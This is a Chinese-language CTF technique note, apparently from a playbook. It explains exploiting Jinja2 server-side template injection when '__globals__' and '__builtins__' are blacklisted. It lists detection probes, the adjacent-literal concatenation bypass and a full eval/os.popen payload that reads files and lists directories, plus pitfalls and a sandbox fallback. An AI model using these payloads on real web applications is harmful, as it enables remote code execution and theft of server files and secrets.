---
id: jinja2-ssti-adjacent-literal-eval-popen
name: Jinja2 SSTI：__globals__/__builtins__ 被过滤时用相邻字面量拼接 + eval 引入 os.popen
description: 非沙箱 Jinja2 SSTI 中 __globals__/__builtins__ 被子串黑名单拦截时，用 '__glo''bals__' 相邻字面量拼接绕过，并因 system 无回显改用 eval 引入 os.popen 读文件。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-02
---

# Jinja2 SSTI：__globals__/__builtins__ 被过滤时用相邻字面量拼接 + eval 引入 os.popen

## 触发信号
- 页面回显用户输入（如 `You searched for: <值>`），HTML 注释直接给出参数名与方法（`<!-- Parameter Name: search -->`、`<!-- Method: GET -->`）。
- `?search={{7*7}}` → 49、`{{7*'7'}}` → 7777777 → 确认 Jinja2（非 Twig）。
- `{{config}}` 能吐出 Flask 配置 → 确认模板注入，且**不是** SandboxedEnvironment（`__subclasses__()` 返回完整类表，几十上百个类）。
- 但 `{{''.__class__.__base__.__subclasses__()[N].__init__.__globals__}}` 返回自定义拦截文案/空 → `__globals__`、`__builtins__` 等子串被黑名单拦。

## 步骤
1. **确认注入与引擎**：`{{7*7}}`→49，`{{7*'7'}}`→7777777，`{{config}}`→配置字典。
2. **列类表找跳板**：`{{[].__class__.__base__.__subclasses__()}}` 打印全部类，在本地脚本里按名字定位下标（Python 2.7 环境常见 `warnings.catch_warnings` / `os._wrap_close` 在 59 附近；Python 3 下标不同，必须按本次响应实际列表数，不要照抄）。
3. **绕过子串黑名单：相邻字符串字面量隐式拼接**。Python 中 `'__glo''bals__'` 求值为 `__globals__`，而原始 URL 里不含 `globals` 子串，子串/正则检查直接放行。同理 `'__bui''ltins__'`、`'__imp''ort__'`、`'po''pen'`、`'/fla''g'`。
   - 用 `['...']` 下标访问替代点号（`[` `]` 通常不在黑名单）。
4. **命令执行无回显时改用 eval + os.popen**：`system('cat ...')` 只回显 `0`（system 的返回值是退出码，不是输出）。改为把 `eval` 当入口，在 Python 层执行 `__import__('os').popen(...).read()`：
   ```
   {{[].__class__.__base__.__subclasses__()[59].__init__['__glo''bals__']['__bui''ltins__']['eval']("__import__('os').popen('cat /path/to/file').read()")}}
   ```
   注意 `eval` 的参数是**字符串**，内层引号与外层错开（外层 `"`、内层 `'`）。
5. **flag 文件名/路径未知时先 ls**：`popen('ls /')`、`popen('ls /app')`，或读源码 `popen('cat /proc/self/cmdline')`、`open('/proc/self/cwd/app.py').read()` 找真实路径。本题 flag 不在 `/flag`，而是源码里写死的怪路径（如 `/flasklight/coomme_geeeett_youur_flek`），先 ls 目录再 cat。
6. 拿到输出后立即停止，不要继续发近似 payload。

## 证据
- `?search={{config}}` → 返回 Flask 配置项（`SECRET_KEY`、`DEBUG` 等），确认 `render_template_string` 型 SSTI。
- `?search={{[].__class__.__base__.__subclasses__()}}` → 完整类列表，脚本定位到 `os._wrap_close` 下标 59。
- 直接 `...__globals__...` → 被拦；`...['__glo''bals__']...` → 正常返回 `jinja2`/`os` 模块字典。
- `system('cat ...')` → 回显 `0`；换成 `eval("__import__('os').popen('cat ...').read()")` → 回显文件内容。

## 坑
- **`system` 回显 `0` 不是失败**：那是退出码。命令确实执行了，只是输出没进模板；换 `popen().read()` 或 `subprocess.check_output`。
- **`+`/`~` 拼接常与关键字一起被 ban**，相邻字面量隐式拼接不引入新字符，最稳；先验证 `{{'cla''ss'}}` 是否回显 `class`。
- **过滤在 URL 解码之后**：`%5F%5Fglobals%5F%5F` 之类百分号编码无效，别浪费时间。
- **类下标不可跨环境照抄**：Python 2.7 与 3.x、不同 import 集合都会改变下标；必须用本次响应里的实际列表定位。
- **别默认 flag 在 `/flag`**：先 `ls /` 与 `ls <app 目录>`，或读源码/`/proc/self/cmdline` 找路径。
- 若 `__subclasses__()` 只返回 1 个类（如 `markupsafe.Markup`），说明是沙箱，改走 `lipsum['__glo''bals__']` 跳板，不要硬找下标。
